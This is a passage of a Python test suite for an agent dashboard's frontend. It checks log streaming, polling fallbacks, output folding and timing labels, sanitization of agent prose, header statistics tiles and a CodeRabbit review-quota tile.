        assert result["closedOnDone"] is True, "no further events are wanted from a finished run"
        assert result["beforeBackfill"] == []
        assert result["afterBackfill"] == ["first", "last"], "the snapshot and the held line must both appear"
        assert result["pollingContinues"] is True, (
            "a run the page thinks is live is read on while its agent is in memory"
        )
        assert result["timersAfterIdleRead"] == 0, "the poll chain ends once the agent has left memory"

    def test_a_failed_backfill_rereads_the_run_instead_of_hiding_the_gap(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _LOG_BACKFILL_FAILS_SCENARIO)
        assert result["before"] == ["before-hide"]
        assert result["streamClosed"] is True
        assert result["afterFailure"] == [], "stale pre-hide lines and the held line are dropped, not shown as complete"
        assert result["fetchesAfterFailure"] == 2, "polling restarts from line 0"
        assert result["afterPoll"] == ["all-1", "all-2"]

    def test_first_open_shows_the_lines_written_before_the_click(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _LOG_FIRST_OPEN_SCENARIO)
        assert result["backfillBeforeConnected"] == 0, "the backfill must wait for the stream to be subscribed"
        assert result["backfillAfterConnected"] == 1
        assert result["heldWhileInFlight"] == [], "lines pushed during the backfill are held, not rendered"
        assert result["afterBackfill"] == ["l1", "l2", "l3"], "l3 is in the snapshot and the stream: once"
        assert result["afterLive"] == ["l1", "l2", "l3", "l4"]

    def test_a_dropped_line_abandons_the_stream_for_a_full_reread(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _LOG_GAP_SCENARIO)
        assert result["backfillsBeforeGap"] == 1
        assert result["streamClosed"] is True, "the stream has a hole the viewer cannot locate"
        assert result["afterStaleSnapshot"] == [], "the abandoned reconcile must not render its snapshot"
        assert result["rereadStarted"] == 2, "polling restarts from line 0"
        assert result["afterReread"] == ["all-1", "all-2", "all-3"]

    def test_a_connected_event_that_never_arrives_falls_back_to_polling(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _LOG_CONNECT_TIMEOUT_SCENARIO)
        assert result["waitMs"] == 3000
        assert result["fetchesBeforeWait"] == 0, "the backfill still waits for the subscription point"
        assert result["silentStreamClosed"] is True
        assert result["fetchesAfterWait"] == 1, "polling reads the run from line 0"
        assert result["silentRendered"] == ["a", "b"], "the panel is not left empty"

    def test_a_connected_event_in_time_cancels_the_wait_and_keeps_the_stream(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _LOG_CONNECT_IN_TIME_SCENARIO)
        assert result["waitCancelled"] is True
        assert result["liveStreamClosed"] is False
        assert result["rendered"] == ["a", "b"]

    def test_renderer_shows_the_time_column_only_when_the_times_differ(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["equalTimesColumn"] is False, "rows stored with one flush time show no column"
        assert result["legacyColumn"] is False
        assert result["legacyHtmlMentionsNull"] is False, "a row without a time must not render null"
        assert result["badTimeHtml"] is False, "an unparseable time is treated as missing"
        assert result["mixedColumn"] is True
        assert result["mixedLabels"] == [True, False, True], "a time is drawn only where the second changes"
        assert (result["liveBefore"], result["liveAfter"]) == (False, True)
        assert result["liveLabels"] == [True, False, True]

    def test_renderer_folds_only_blocks_over_twenty_lines_whatever_their_kind(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        open_block = [{"count": "", "open": True, "folded": False}]
        assert result["foldOne"] == open_block, "a single tool call stays visible"
        assert result["foldNineteen"] == open_block
        assert result["foldTwenty"] == open_block, "a block folds when it passes 20 lines, not at 20"
        assert result["foldTwentyFive"] == [{"count": "25 tool calls", "open": False, "folded": True}]
        assert result["foldTextLines"] == [{"count": "25 lines", "open": False, "folded": True}]
        assert result["foldLogLines"] == [{"count": "22 lines", "open": False, "folded": True}]
        assert result["mixedKindBlocks"] == 3, "a block ends where the kind changes"

    def test_renderer_updates_a_fold_in_place_and_keeps_the_readers_toggle(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["foldLast"] == " [Grep] last one"
        assert result["foldCountGrown"] == "22 tool calls"
        assert result["foldGrewInPlace"] is True, "a growing block updates its count without redrawing the pane"
        assert result["readerToggleKept"] is True, "a fold the reader opened is not collapsed again by a new line"
        assert result["foldBodyHasEveryRow"] == 23

    def test_renderer_keeps_errors_visible_outside_any_fold(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["foldsAfterErrors"] == 2, "an error row ends the block and the next call opens a new one"
        assert result["visibleOutsideFold"] == [True, True], "repeated errors stay outside the fold"
        assert result["foldBodyTexts"] == ["Bash cmd 0", "Bash cmd 1", "Bash cmd 2"], (
            "a tool call is its chip and argument"
        )

    def test_renderer_shows_a_structlog_line_as_badge_event_and_chips_without_its_own_clock(
        self, tmp_path: Path
    ) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["structNoClock"] is True, "the time column is the only clock"
        assert result["zonedTimeTooltip"] is True, "a zoned logged time stays reachable in the badge's tooltip"
        assert result["structBadge"] is True
        assert result["structRowWarn"] is True, "a warning row carries the warning rail class"
        assert result["structChips"] == [True, True]
        assert result["structNoStreamTag"] is True
        assert result["naiveTimeDropped"] is True, "a time with no zone is not a second clock in the text either"
        assert result["naiveTimeTooltip"] is True, "the logged time stays reachable in the badge's tooltip"
        assert result["naiveTimeNoLabel"] == 0, "a time with no zone cannot be compared, so it never labels a group"
        assert result["oddContext"] is True, "a context that is not only key=value pairs is kept whole"

    def test_renderer_shows_the_logged_time_of_a_row_with_no_write_time(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["legacyLogTimes"] == [
            [result["legacyLogExpected"], True],
            ["12:00:07", True],
            ["", False],
        ], "a legacy log row keeps its own clock in the time column, marked as a logged time"
        assert result["legacyLogColumn"] is True, "the time column is shown for it"

    def test_renderer_labels_a_replayed_log_group_once(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["clusterCount"] == 2, "one label per group: an on-time log line ends the first"
        assert result["clusterLate"] == ["30m 2s", "1h 0m"]
        assert result["onTimeClusters"] == 0
        # The clocks are local time, so only the wording and the offset are pinned.
        labels = [re.sub(r"\d\d:\d\d:\d\d", "T", label) for label in result["futureLogClusters"]]
        assert labels == [
            "Log clock ahead: logged T, written T (1h 0m early)",
            "Replayed log: logged T, written T (1h 0m late)",
        ], "a line ahead of its write time is labelled too, and a change of direction starts a new group"
        assert result["replayAtSixty"] == 0, "a line exactly a minute late is on time"
        assert result["replayAtSixtyOne"] == 1, "a line more than a minute late is replayed"
        assert result["unknownTimeClusters"] == 0, "a row with no write time cannot be called late"

    def test_renderer_draws_a_quiet_divider_only_for_a_pause_of_more_than_a_minute(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["shortPauseGaps"] == 0
        assert result["gapTexts"] == ["quiet for 4m 34s"]
        assert result["gapAtSixty"] == 0, "a pause of exactly a minute is not a divider"
        assert result["gapAtSixtyOne"] == 1
        assert result["gapInBlock"] == [[0, 0], 1], "a pause inside a run ends the block: no divider in a fold body"
        assert result["gapSplitFolds"] == [
            {"count": "25 tool calls", "open": False, "folded": True},
            {"count": "26 tool calls", "open": False, "folded": True},
        ]
        assert result["gapBeforeError"] is True
        assert result["legacyGaps"] == 0, "rows without a write time have no gap"
        assert result["outOfOrderGaps"] == 0, "a row stamped earlier does not move the baseline back"
        assert result["slowChain"] == {"folded": 0, "blocks": 25, "gaps": 24}, (
            "slow calls a minute or more apart keep their own rows and dividers instead of folding"
        )

    def test_renderer_renders_markdown_only_for_agent_prose_with_a_markdown_signal(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["mdRendered"] == [True, True, False, False, False, False, False, False]
        assert result["mdLink"] == [True, False], "a link target is a signal, brackets alone are not"
        assert result["mdProseRowClass"] is True
        assert result["mdUntrusted"] is True, "agent prose is rendered as untrusted markdown"
        assert result["plainRowClass"] is True, "plain text keeps the plain row class"
        assert result["noMarkdownLibrary"] == "Staged `two` &lt;b&gt;changes&lt;/b&gt;", (
            "without the markdown helper the text is escaped, never inserted raw"
        )
        assert result["proseBracketLiteral"] == "[Note] check the migration"

    def test_renderer_draws_a_tool_call_as_a_chip_and_an_escaped_argument(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["toolClasses"] == [
            "out-tool-exec",
            "out-tool-write",
            "out-tool-read",
            "out-tool-agent",
            "out-tool-mcp",
            "out-tool-read",
            "out-tool-read",
        ]
        assert result["toolNoArg"] is True
        assert result["toolArgEscaped"] is True

    def test_renderer_summarises_a_folded_stderr_block_without_the_stream_prefix(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["stderrFoldLast"] == " trace 21"

    def test_renderer_summarises_a_folded_traceback_with_its_exception_line(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["tracebackFold"] == [{"count": "23 lines", "open": False, "folded": True}]
        assert result["tracebackFoldLast"] == " ValueError: bad value for --limit", (
            "the exception line, not the make error stderr printed after it"
        )
        assert result["tracebackVariants"] == [
            " Exception: boom",
            " httpx.ReadTimeout: timed out",
            " StopIteration",
            " RuntimeError: wrapped",
            " ValueError: boom",
        ], "the exception line is found by position, whatever its name and however the traceback is framed"

    def test_agent_prose_reaches_the_pane_only_through_the_real_sanitizing_markdown_helper(
        self, tmp_path: Path
    ) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["xssSanitizerSawPayload"] is True, "renderMarkdown() must hand marked's output to DOMPurify"
        assert result["xssPaneClean"] is True, "no handler or script from agent prose reaches the pane"

    def test_agent_prose_never_loads_an_image_and_its_links_open_a_new_tab(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["imgNoImage"] is True, "no <img> from agent prose reaches the pane"
        assert result["imgAsLink"] is True, "a markdown image becomes a link to its URL"
        assert result["linkNewTab"] is True, "a link opens a new tab with no opener or referrer"
        assert result["untrustedConfig"] is True, "agent prose is sanitized with the untrusted config"
        assert result["hooksRemoved"] == 0, "the link hook is removed after each call"

    def test_renderer_styles_a_structlog_line_as_its_own_kind(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["logKind"] is True
        assert result["logPlainText"] is True

    def test_a_stderr_prefixed_sova_log_line_is_a_log_row_and_an_error_level_one_an_error_row(
        self, tmp_path: Path
    ) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["stderrLogKind"] is True, "SOVA logs through stderr: the prefix must not hide its kind"
        assert result["stdoutLogKind"] is True
        assert result["stderrTraceKind"] is True, "unstructured stderr text stays a stderr line"
        assert result["stderrRunFolds"] == [{"count": "25 lines", "open": False, "folded": True}]
        assert result["stderrErrorVisible"] == [True], "an error-level line stays visible outside the folded run"

    def test_a_prefixed_plain_error_line_is_an_error_row_outside_the_fold(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["stderrPlainFolds"] == [{"count": "25 lines", "open": False, "folded": True}]
        assert result["stderrPlainErrorsVisible"] == [True, True], "both prefixed error forms stay outside the fold"

    def test_a_row_after_a_folded_block_is_labelled_but_not_after_a_visible_run(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["labelAfterFold"] is True
        assert result["labelsAfterShortRun"] == [True, False, False]

    def test_renderer_caps_the_lines_it_holds_and_says_so(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["cappedHeld"] == 5099, "trims back to 5000 once 500 over, then keeps appending"
        assert result["cappedTotal"] == 5600
        assert result["cappedMarker"] == "501 earlier lines not shown"
        assert result["cappedFirstKept"] == "line 501"
        assert (result["bigReadHeld"], result["bigReadTotal"]) == (5000, 5200)

    def test_a_redraw_follows_the_tail_only_for_a_reader_at_the_bottom(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["extendKeepsFold"] is True, "a read that extends the held lines draws only the new ones"
        assert result["extendRows"] == 26
        assert result["redrawKeepsScroll"] == 200
        assert result["rewriteKeepsScroll"] == 200
        assert result["redrawAtBottomFollows"] == 1000

    def test_renderer_escapes_text_and_survives_a_rebuilt_pane(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert "<script>" not in result["escaped"]
        assert "&lt;script&gt;" in result["escaped"]
        assert "&quot;q&quot;" in result["escaped"]
        first, second, third = result["attached"]
        assert first == ["a", "b"], "the detached pane is left as it was"
        assert second == ["a", "b", "c"], "a new pane gets every held line and then follows"
        assert third == ["a", "b", "c", "d"], "a line appended with no pane is held for the next one"
        assert result["attachedCount"] == 4

    def test_renderer_follows_the_tail_only_while_the_reader_is_at_the_bottom(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["scrolledUpStays"] == 0
        assert result["atBottomFollows"] == 1000

    def test_renderer_clears_a_rebuilt_panes_placeholder_only_once_a_read_landed(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_RENDERER_SCENARIO)
        assert result["emptyReadPane"] == "", "a run with no output must not show Loading... forever"
        assert result["unreadPane"] == "Loading...", "a pane waiting for its first read keeps the placeholder"

    def test_stream_reads_a_finished_run_once_and_keeps_a_paused_one_streaming(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        assert result["finishedFetches"] == 1
        assert result["finishedTexts"] == ["done a", "done b"]
        assert result["finishedTimers"] == 0, "a finished run's one read is not rescheduled"
        assert result["finishedEventSources"] == 0
        assert result["finishedEnsureFetches"] == 1, "a fully read finished run is not read again"
        assert result["pausedUsesStream"] is True

    def test_a_polling_fallback_ends_once_the_run_is_finished(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        assert result["finishedFallbackReads"] == 1, "the last read still picks up the run's final lines"
        assert result["finishedFallbackReschedules"] == 0, "a finished run is not polled forever"
        assert result["finishedFallbackNewSources"] == 0, "ensure() does not reopen the stream"

    def test_a_stream_the_server_ends_on_a_live_run_is_polled_on_not_restarted(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        assert result["doneLivePollUrls"] == ["/api/agents/21/output?since=0"], "a read from line 0, never a count"
        assert result["doneEnsureFetches"] == 0, "ensure() on a polled run neither re-reads nor restarts it"
        assert result["doneEnsureNewSources"] == 0
        assert result["doneKeepsLines"] == ["kept line"]
        assert result["doneFinalReschedules"] == 0

    def test_a_run_restarted_under_the_same_id_is_streamed_again(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        assert result["restartNewSources"] == 1, "ensure() moves a fully read finished run back to a live stream"
        assert result["restartTexts"] == ["done a", "done b", "after restart"]

    def test_a_stream_ended_on_an_evicted_snapshot_rereads_from_zero_without_duplicates(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        assert result["evictedPollUrls"] == ["/api/agents/31/output?since=0"]
        assert (result["evictedHeld"], result["evictedTotal"]) == (5000, 5000)
        assert result["evictedFirst"] == "ev 1000"

    def test_a_gap_fallback_on_a_run_past_the_buffer_cap_keeps_appending_new_lines(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        assert result["lifePollUrls"] == ["/api/agents/51/output?since=6000", "/api/agents/51/output?since=6003"], (
            "the cursor is the run's lifetime line count (seq), not a count of the lines drawn from the capped buffer"
        )
        assert result["lifeLast"] == ["life 6000", "life 6001", "life 6002", "life 6003"]
        assert result["lifeHeld"] == 5004
        assert result["lifeDistinct"] is True

    def test_an_agent_leaving_memory_mid_chain_is_re_read_from_zero_with_no_duplicates(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        assert result["goneHeldInMemory"] == 5000
        assert result["gonePollUrls"] == ["/api/agents/52/output?since=12000", "/api/agents/52/output?since=0"], (
            "a stored line number is no index into the buffer, so the read after it left memory starts over"
        )
        assert (result["goneHeld"], result["goneTotal"]) == (5000, 12003)
        assert result["goneDistinct"] is True, "no line is drawn twice"
        assert result["goneLast"] == ["st 12000", "st 12001", "st 12002"], "the stderr lines stored at finalize show"

    def test_a_tab_return_after_the_agent_left_memory_rereads_the_run_from_zero(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        assert result["tabReturnUrls"] == ["/api/agents/52/output?since=0"], (
            "the in-memory seq must not go out as a stored line_number after the agent left memory"
        )
        assert result["tabReturnDistinct"] is True, "no line is drawn twice"
        assert result["tabReturnLast"] == ["st 12000", "st 12001", "st 12002"]
        assert result["tabReturnTotal"] == 12003

    def test_a_chain_that_ended_on_a_paused_run_is_not_restarted_until_its_status_changes(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        for prefix in ("gone", "idle"):
            assert result.get(prefix + "EnsureFetches", result.get(prefix + "NewFetches")) == 0, prefix
            assert result.get(prefix + "EnsureClears", result.get(prefix + "NewClears")) == 0, prefix
            assert result.get(prefix + "EnsureSources", result.get(prefix + "NewSources")) == 0, prefix
        assert result["goneEnsureTimers"] == 0
        assert result["idleNewTimers"] == 0
        assert result["goneResumeSources"] == 1, "a status change (resume) opens the stream again"

    def test_a_long_finished_run_is_drawn_in_one_pass(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        assert result["bigRunRedraws"] == 1, "a first read must not lay the pane out once per line"
        assert (result["bigRunHeld"], result["bigRunTotal"]) == (5000, 6000)

    def test_stream_output_event_is_json_with_the_time_and_the_exact_text(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        assert result["jsonEventTexts"] == ["line with\nnewline and \\ backslash"]
        assert result["jsonEventHasTimeSpan"] is True

    def test_two_streams_on_one_page_keep_their_own_state_and_stop_cleanly(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _OUTPUT_STREAM_SCENARIO)
        assert result["panes"] == [1, ["only on the other pane"]]
        assert result["listeners"] == 2
        assert result["eventSourcesAfterEnsure"] == 2, "re-attaching the same running run never reopens the stream"
        assert result["rebuiltTexts"] == ["line with\nnewline and \\ backslash"]
        assert result["stoppedClosed"] is True
        assert result["otherClosed"] is False
        assert result["listenersAfterStop"] == 1
        assert result["runIdAfterStop"] is None
        assert result["listenersAfterBoth"] == 0

    def test_pr_tracker_never_turns_a_failed_load_into_no_open_prs(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _PR_TRACKER_FAILED_LOAD_SCENARIO)
        assert result["beforeAnyLoad"] == "", "a filter click before the first load paints nothing"
        assert "Failed to load open PRs" in result["afterFailedLoad"]
        assert result["afterFilterClickOverFailure"] == result["afterFailedLoad"]
        assert result["afterRecovery"] is True, "the next good poll renders the list"

    def test_pr_tracker_mine_matches_author_or_assignee_once_in_any_case(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _PR_TRACKER_MINE_SCENARIO)
        assert result["mine"] == [[1, 1], [2, 1], [3, 1], [4, 1]], "author or assignee, each PR once"

    def test_a_collapsed_pr_group_expands_and_collapses_on_successive_clicks(self, tmp_path: Path) -> None:
        """Collapsed on first render means a class togglePrGroup can clear, not a bare `hidden` attribute."""
        result = self._run(tmp_path, _PR_GROUP_TOGGLE_SCENARIO)
        assert result["rendered"] is True
        assert result["visible"] == [False, True, False, True]

    def test_modules_evaluate_when_storage_throws(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _THROWING_STORAGE_SCENARIO)
        assert result == {"pr-tracker": "evaluated", "../work/board": "evaluated"}

    def test_interrupted_banner_loads_on_open_and_tab_return_without_a_socket(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _INTERRUPTED_WITHOUT_SOCKET_SCENARIO)
        assert result["afterLoad"] == 1
        assert result["afterTabReturn"] == 2

    def test_memory_banner_names_the_cause_of_each_reading(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _MEMORY_BANNER_SCENARIO)
        system = "operating system reports critical memory pressure"
        assert result["fetches"] == 1, "the widget's shared readings feed the banner after the first one"
        assert result["seeded"][0] is True
        assert system in result["seeded"][1]
        *shown, cleared = result["drawn"]
        assert [
            (visible, "Low available memory: 0.5 GB" in html, "Low available memory: 2.0 GB" in html, system in html)
            for visible, html in shown
        ] == [
            (True, True, False, False),
            (True, True, False, True),
            (True, False, False, True),
            (True, False, True, False),
        ]
        assert cleared[0] is False

    def test_interrupted_banner_names_the_validation_reason(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _INTERRUPTED_REASON_SCENARIO)
        restart = "interrupted when the dashboard was restarted"
        assert "PR head baseline was unavailable &lt;b&gt;" in result["withReason"]
        assert restart not in result["withReason"]
        assert restart in result["withoutReason"]
        # A restart's stale-run sweep message is not a validation reason: the restart wording stays.
        assert restart in result["sweepInterrupted"]
        assert "Stale run recovered" not in result["sweepInterrupted"]

    def test_agent_limit_shows_the_pool_count_and_one_stepper_updated_in_place(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _AGENT_LIMIT_SCENARIO)
        assert result["running"] == "2", "the running count is the pool's, the number the limit check uses"
        # No value: the stepper loads its own.
        assert result["made"] == [{"key": "max_parallel_agents", "min": 1, "step": 1}]
        assert result["mounted"] == 1
        assert result["runningAfterPoll"] == "1"
        assert result["madeAfterPoll"] == 1, "a board load must update the stepper, not replace it mid-save"
        assert result["setValues"] == [4, 3]

    def test_a_poll_that_overlapped_a_save_does_not_reset_the_limit(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _AGENT_LIMIT_SCENARIO)
        assert result["runningAfterStalePoll"] == "0", "the running count still updates"
        assert result["setValuesAfterStalePoll"] == [4, 3], "the limit from a response that predates a save is dropped"

    def test_header_stats_tiles(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _HEADER_STATS_SCENARIO)
        normal = result["normal"]
        assert normal["hdr-success"]["text"] == "75%"
        assert normal["hdr-success-count"]["text"] == "15 of 20 runs"
        assert normal["hdr-success-detail-text"]["text"] == ""
        assert normal["hdr-success-detail-trend"]["text"] == "70% the week before"
        assert normal["hdr-success-detail-trend"]["classes"] == ["sova-tone-good"]
        assert normal["hdr-success-tile"]["tip"] == (
            "Developer runs: 94% (59 of 63), 83% the week before\n"
            "Left out of the rate: 2 stopped by you, 1 paused by SOVA: runaway guard (1)\n"
            "30 days: 80%"
        )
        assert normal["hdr-merged"]["text"] == "6"
        assert normal["hdr-merged-count-text"]["text"] == "PRs, "
        assert normal["hdr-merged-count-trend"]["text"] == "4 the week before"
        assert normal["hdr-merged-count-trend"]["classes"] == ["sova-tone-good"]
        assert normal["hdr-merged-detail-text"]["text"] == "$10.33 per PR, "
        assert normal["hdr-merged-detail-trend"]["text"] == "down from $20.00"
        assert normal["hdr-merged-detail-trend"]["classes"] == ["sova-tone-good"]
        assert normal["hdr-merged-tile"]["tip"] == (
            "5 of the 6 PRs merged in the last 7 days had a SOVA run\n2 bot PRs left out"
        )
        assert result["mergedHidden"] is False
        assert normal["hdr-spend"]["text"] == "$3.50"
        assert normal["hdr-spend-detail-text"]["text"] == "$62 in 7 days, "
        assert normal["hdr-spend-detail-trend"]["text"] == "down from $80"
        assert normal["hdr-spend-detail-trend"]["classes"] == ["sova-tone-good"], "only the phrase carries the tone"
        assert normal["hdr-spend-detail-text"]["classes"] == []
        assert normal["hdr-spend-tile"]["tip"] == (
            "Today starts at midnight, your time (CET)\nLast 30 days: $1,356, about $45 a day\n"
            "Spent on runs that failed, were paused or were stopped: $19 (6%)"
        )

    def test_header_stats_sparse_and_unknown_figures_are_never_zero(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _HEADER_STATS_SCENARIO)
        sparse = result["sparse"]
        assert sparse["hdr-success"]["text"] == "--", "under ten finished runs show the counts, not a rate"
        assert sparse["hdr-success-count"]["text"] == "3 of 4 runs"
        assert sparse["hdr-success-detail-text"]["text"] == "too few finished runs for a rate"
        assert sparse["hdr-success-detail-trend"]["text"] == ""
        assert sparse["hdr-merged-count-text"]["text"] == "PRs, "
        assert sparse["hdr-merged-count-trend"]["text"] == "0 the week before"
        assert sparse["hdr-merged-count-trend"]["classes"] == []
        assert sparse["hdr-merged-detail-text"]["text"] == "Cost per PR n/a"
        assert sparse["hdr-merged-detail-trend"]["text"] == ""
        assert sparse["hdr-spend-detail-text"]["text"] == "$0 in 7 days", "no prior week: no comma, no comparison"
        assert sparse["hdr-spend-detail-trend"]["text"] == ""
        assert sparse["hdr-spend-detail-trend"]["classes"] == []
        assert sparse["hdr-success-tile"]["tip"].startswith("Developer runs: 1 of 2\n")
        unavailable = result["unavailable"]
        assert unavailable["hdr-merged"]["text"] == "unknown"
        assert unavailable["hdr-merged-detail-text"]["text"] == "GitHub could not be reached"
        assert unavailable["hdr-merged-detail-trend"]["text"] == ""
        assert unavailable["hdr-success"]["text"] == "75%", "a GitHub failure leaves the success tile alone"
        assert unavailable["hdr-spend"]["text"] == "$3.50"
        assert "Spent on runs that failed" in unavailable["hdr-spend-tile"]["tip"], "database-only, so GitHub-proof"
        assert "Spent on runs that failed" in result["unsupportedSpendTip"]
        assert result["unsupportedHidden"] is True

    def test_header_trend_wording_and_colour(self, tmp_path: Path) -> None:
        trends = self._run(tmp_path, _HEADER_STATS_SCENARIO)["trends"]
        assert [(t["text"], t["tone"]) for t in trends] == [
            ("up from 72", "good"),
            ("down from 72", "bad"),
            ("up from 0", ""),
            ("same as 5", ""),
            ("down from 80", "good"),
            ("up from 80", "bad"),
            ("", ""),
            ("90% the week before", "good"),
            ("36 the week before", "bad"),
        ]

    def test_header_coderabbit_tile_states(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _HEADER_CODERABBIT_SCENARIO)
        assert result["switchHost"] == [["external_reviews.coderabbit.trigger_review", "Ask on new PRs"]], (
            "the tile's switch host holds the shared settingSwitch for the review trigger, which saves the setting"
        )
        below = result["below10"]
        assert (below["hidden"], below["number"], below["of"]) == (False, "1", "of 1 available this hour")
        assert (below["width"], below["usedUp"], below["peach"]) == ("100%", False, False)
        assert below["tip"].startswith(
            "The repo has 3 stars. Below 10: no auto-review, one @coderabbitai review an hour. "
            "From 10 stars: auto-review and 4 an hour"
        )
        assert "posts @coderabbitai review on each PR SOVA opens" in below["tip"]

        used = result["below10Used"]
        assert (used["number"], used["of"], used["width"]) == ("0", "of 1, next in 13 min", "0%")
        assert (used["peach"], used["usedUp"]) == (True, True)

        eligible = result["eligible"]
        assert (eligible["number"], eligible["of"], eligible["width"]) == ("3", "of 4 available, auto-review", "75%")
        assert eligible["tip"].startswith("The repo has 25 stars, so CodeRabbit reviews every PR by itself, 4 an hour")
        oss = result["ossEligible"]
        assert oss["tip"].startswith("The repo has 50 stars, so CodeRabbit reviews every PR by itself, 5 an hour"), (
            "the tooltip names the limit in force, not the plan's 10-star figure"
        )

        unlimited = result["unlimited"]
        assert (unlimited["number"], unlimited["of"], unlimited["width"]) == ("No limit", "", "100%")
        assert unlimited["usedUp"] is False, "a limit of 0 is never used up, so never shows next in N min"

        explicit = result["explicit8"]
        assert (explicit["number"], explicit["of"]) == ("8", "of 8 available this hour")
        assert explicit["tip"].startswith(
            "Limit set in settings: 8 an hour. The repo has 3 stars. Below 10 stars CodeRabbit does not auto-review"
        ), "an explicit limit is stated as the operator's, never as the star rule's one an hour"
        assert "one @coderabbitai review an hour" not in explicit["tip"]
        assert result["explicit0"]["number"] == "No limit"
        assert result["explicit0"]["tip"].startswith(
            "Limit set in settings: no limit. The star count is unknown. Below 10 stars"
        )
        assert result["explicitEligible"]["tip"].startswith(
            "Limit set in settings: 2 an hour. CodeRabbit reviews every PR by itself"
        )
        assert "From 10 stars: auto-review and one an hour per 10 stars, up to 10" in result["ossBelow10"]["tip"], (
            "oss grows with the stars, so the tooltip gives a range, not the 10-star floor"
        )
        assert "auto-review and 4 an hour" in below["tip"], "a plan with a fixed limit still states it"

        assert "The star count is unknown" in result["unknownStars"]["tip"]
        assert result["unknownStars"]["of"] == "of 1 available this hour"
        assert result["paid"]["tip"].startswith("Your CodeRabbit plan reviews every PR by itself, 5 an hour")

    def test_header_coderabbit_tile_hidden_unless_configured_and_keeps_the_switch_when_not_tracked(
        self, tmp_path: Path
    ) -> None:
        result = self._run(tmp_path, _HEADER_CODERABBIT_SCENARIO)
        tracked_off = result["notTracked"]
        assert tracked_off["hidden"] is False, "listed but not tracked: the tile stays"
        assert tracked_off["of"] == "Not tracked, SOVA does not wait for a free review"
        assert (tracked_off["numberHidden"], tracked_off["barHidden"]) == (True, True)
        assert tracked_off["tip"] == "Ask on new PRs posts @coderabbitai review on each PR SOVA opens."
        assert result["notConfigured"]["hidden"] is True, "not listed in external_reviews.tools: no tile"
        assert result["failed"]["hidden"] is True, "a failed read leaves the tile as the last answer left it"
        assert result["failed"]["of"] == "Could not load the quota"
        after = result["failedAfterShown"]
        assert (after["hidden"], after["number"], after["of"]) == (False, "--", "Could not load the quota")
        assert (after["barHidden"], after["peach"], after.get("tip")) == (True, False, None), (
            "a failed reload must not leave the last figure, bar or rule up as if current"
        )


class TestRenderIfChanged:
    def _run(self, body: str) -> object:
        require_node("node is required to run renderIfChanged")
